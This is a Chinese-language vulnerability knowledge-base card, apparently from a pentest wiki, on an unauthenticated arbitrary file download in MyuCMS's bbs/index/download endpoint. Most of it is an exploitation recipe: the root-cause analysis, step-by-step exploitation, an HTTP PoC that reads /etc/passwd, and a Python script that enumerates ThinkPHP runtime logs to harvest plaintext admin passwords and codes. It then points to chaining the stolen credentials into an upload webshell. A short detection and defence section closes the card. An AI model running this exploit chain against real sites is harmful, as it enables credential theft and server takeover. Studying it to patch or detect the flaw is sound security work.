---
id: web-generic-file-inclusion-myucms-bbs-download-log-credential
title: MyuCMS 前台未授权任意文件下载（bbs/index/download 的 is_file+readfile）：枚举 ThinkPHP runtime 日志提取后台账号密码口令
type: scenario
domain: web
path: web/generic/file-inclusion
technique: myucms-bbs-download-arbitrary-read-log-credential
tags:
- php
- myucms
- thinkphp
- arbitrary-file-read
- file-download
- log
- credential
- unauth
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1231
  verified_at: '2026-12-14T07:53:03+08:00'
  notes: 已对照原文及全部14张图片核对：图03控制器download分发、图04/05/06 is_file与readfile下载etc passwd、图07/09日志PARAM明文记录username password kouling、图08按年月日枚举脚本均一致；throw_exception未定义报ErrorException有图05佐证；affected_versions原文未标注版本故未设置
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-myucms-bbs-download-log-credential/
draft: false
kb_aliases:
- MyuCMS 任意文件下载
- bbs/index/download url 任意读
- url=/etc/passwd 下载
- ThinkPHP 日志泄露后台口令
- runtime/log 枚举下载
---

## 一句话结论

MyuCMS 前台 `bbs/index/download` 不校验登录、不过滤 `url` 参数，进入 `Http::download()` 后 `is_file()` 成立即 `readfile()`，可下载服务器任意可读文件（原文演示 `/etc/passwd`）；进一步按 `runtime/log/YYYY/MM/DD.log` 枚举下载 ThinkPHP 运行日志，日志以 `[ info ] [ PARAM ]` 明文记录后台登录 POST 的 `username`/`password`/`kouling`（口令），脚本批量拉取即可拿到后台凭据登录后台。

## 原理

- **入口与参数映射**：`application/bbs/controller/Index.php` 的 `download($url,$name,$local)` 在 `local == 1` 时调用下载类的 `download($url,$name)`；`url` 即被下载的文件路径，`name` 为保存文件名。整个方法没有登录校验，也没有对 `url` 做目录、协议或后缀过滤。
- **sink**：`Http::download($filename,$showname='',$content='',$expire=180)` 中 `if(is_file($filename))` 成立就继续，取 `filesize()`、发下载头，最后 `$content==''` 时 `readfile($filename)`。`is_file` 对任意可读绝对路径返回 true，因此 `/etc/passwd`、站点源码、日志、配置等都可直接下载；文件不存在时才会走到 `throw_exception()`（该函数在文中环境未定义，会报 ErrorException，但存在文件不受影响）。
- **日志泄露凭据**：MyuCMS 基于 ThinkPHP，运行日志写在站点 `runtime/log/<年>/<月>/<日>.log`（原文环境为 `/www/wwwroot/<站点>/runtime/log/2019/MM/DD.log`）。日志级别开启时，框架把每次请求的 `[ info ] [ HEADER ]` 与 `[ info ] [ PARAM ]` 数组写入日志；后台登录接口 `admin/login/index` 的 POST 参数 `username`、`password`、`kouling`（口令/验证码）全部以明文出现在 `PARAM` 数组中（原文日志可见 `'username'=>'admin','password'=>'admin','kouling'=>'123456'` 及真实站点的 `password=>admin2019`）。
- **为什么组合成立**：任意文件下载把"服务器本地文件"变成"HTTP 可获取资源"，日志路径按年月日可枚举（12 个月 × 31 天），用脚本遍历下载并 grep `kouling` 即可稳定拿到后台凭据；原文即用 Python 遍历下载后登录后台，再经后台任意上传 getshell。
- **其它**：该下载接口同时也是 PHAR 反序列化触发点（`url=phar://...`，见关联卡），说明同一 sink 兼具任意读与反序列化两种利用方式。

## 触发条件

- 目标为 MyuCMS（原文未标注具体版本，以实际源码为准），`index.php/bbs/index/download` 可公网访问且未鉴权。
- Web 进程对目标文件有读权限（站点日志、系统文件默认可读）。
- ThinkPHP 日志开启且记录请求参数（调试/详细日志级别），后台登录接口参数名与原文一致。
- 已知或可推断站点绝对路径（报错页、phpinfo、常见 `/www/wwwroot/<域名>` 布局）。

## 利用步骤

1. 验证任意读：`GET /index.php/bbs/index/download?url=/etc/passwd&name=1.txt&local=1`，响应即文件内容/下载。
2. 推断站点根路径（错误信息、默认 `/www/wwwroot/<域名>` 等）。
3. 遍历年月日下载日志：`url=/www/wwwroot/<站点>/runtime/log/2019/{MM}/{DD}.log&name={DD}.txt&local=1`，保存响应中含 `kouling` 的日志。
4. 在日志中提取后台登录 `PARAM` 数组的 `username`、`password`、`kouling`。
5. 打开后台登录页 `admin.php/login/index`，提交三字段登录；随后可用后台 Forum 上传 getshell（见关联卡）。
6. 日志被轮转/清理时，缩短时间范围并对当天日志高频轮询。

## PoC

```http
GET /index.php/bbs/index/download?url=/etc/passwd&name=1.txt&local=1 HTTP/1.1
Host: target
```

日志枚举（原文思路的最小化）：

```python
import requests
base = "http://target/index.php/bbs/index/download"
for m in range(1, 13):
    for d in range(1, 32):
        log = f"/www/wwwroot/<site>/runtime/log/2019/{m:02d}/{d:02d}.log"
        r = requests.get(base, params={"url": log, "name": f"{d}.txt", "local": 1})
        if "kouling" in r.text:
            print(log)
            print(r.text)
```

## 变体与关联

- 同接口 PHAR 反序列化（`url=phar://uploads/...`）见 [[web-php-deserialization-myucms-download-is-file-phar-thinkphp50-file-delete]]。
- 日志凭据思路的通用版：ThinkPHP runtime/log 直接 Web 可读见 [[web-php-framework-thinkphp-runtime-log-web-exposure-app-debug]]；日志泄露激活 token/短信验证码见 [[web-php-framework-thinkphp-runtime-log-activation-token-sms-code-reuse]]。本条差异是日志不可直读时用任意文件下载取日志。
- 后续利用：后台 `admin.php/forum/doUploadPic` 任意上传，见 [[web-generic-file-upload-myucms-forum-douploadpic-any-file]]。
- 若日志被关闭，可改下载站点配置文件（数据库账号）、源码中的密钥或 `.env`。

## 检测与防御

- 检测：`bbs/index/download` 的 `url` 参数出现绝对路径、`..`、`runtime/log`、`phar://`；同一来源短时间遍历大量年月日路径；日志文件中出现异常下载请求。
- 防御：下载接口做登录校验、文件名白名单与固定目录校验（`basename` + realpath 前缀），禁止绝对路径与协议前缀；Web 进程禁止读取 runtime 日志之外的本站文件；ThinkPHP 关闭调试日志或不记录请求参数（尤其口令字段）；后台口令定期轮换。
